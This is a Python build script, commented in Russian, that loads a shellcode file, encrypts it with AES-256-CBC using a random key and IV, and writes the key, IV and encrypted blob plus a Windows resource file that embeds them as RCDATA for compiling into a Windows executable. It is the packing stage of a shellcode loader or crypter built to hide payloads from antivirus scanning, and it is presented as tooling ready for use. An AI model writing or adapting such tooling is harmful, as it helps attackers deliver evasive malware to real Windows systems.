import base64
import os
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.backends import default_backend

def pad(data: bytes) -> bytes:
    """Дополняем данные по стандарту PKCS7 под размер блока AES (16 байт)"""
    block_size = 16
    padding_len = block_size - (len(data) % block_size)
    return data + bytes([padding_len] * padding_len)

def build_resources():
    bin_path = "payload.bin"
    rc_path = "resources.rc"

    if not os.path.exists(bin_path):
        print(f"[-] Ошибка: Файл шеллкода '{bin_path}' не найден!")
        return

    # 1. Читаем шеллкод
    with open(bin_path, "rb") as f:
        plaintext = f.read()

    print(f"[+] Загружен шеллкод: {len(plaintext)} байт")

    # 2. Генерируем AES-256 ключ (32 байта) и IV (16 байт)
    key = os.urandom(32)
    iv = os.urandom(16)

    # 3. Шифруем AES-CBC
    padded_data = pad(plaintext)
    cipher = Cipher(algorithms.AES(key), modes.CBC(iv), backend=default_backend())
    encryptor = cipher.encryptor()
    ciphertext = encryptor.update(padded_data) + encryptor.finalize()

    # 4. Сохраняем сырые бинарники, которые поедут на Windows для сборки
    with open("key.bin", "wb") as f: f.write(key)
    with open("iv.bin", "wb") as f: f.write(iv)
    with open("blob.bin", "wb") as f: f.write(ciphertext)

    # 5. Генерируем resources.rc, ссылающийся на эти бинарники
    rc_content = """#define IDR_KEY     101
#define IDR_IV      102
#define IDR_PAYLOAD 103

IDR_KEY     RCDATA "key.bin"
IDR_IV      RCDATA "iv.bin"
IDR_PAYLOAD RCDATA "blob.bin"
"""
    with open(rc_path, "w", encoding="utf-8") as f:
        f.write(rc_content)

    print("[+] Успешно! Сгенерированы файлы для сборки на Windows:")
    print("    - key.bin")
    print("    - iv.bin")
    print("    - blob.bin")
    print("    - resources.rc")
    print(f"    - Ключ: {len(key)} байт | IV: {len(iv)} байт | BLOB: {len(ciphertext)} байт")

if __name__ == "__main__":
    build_resources()
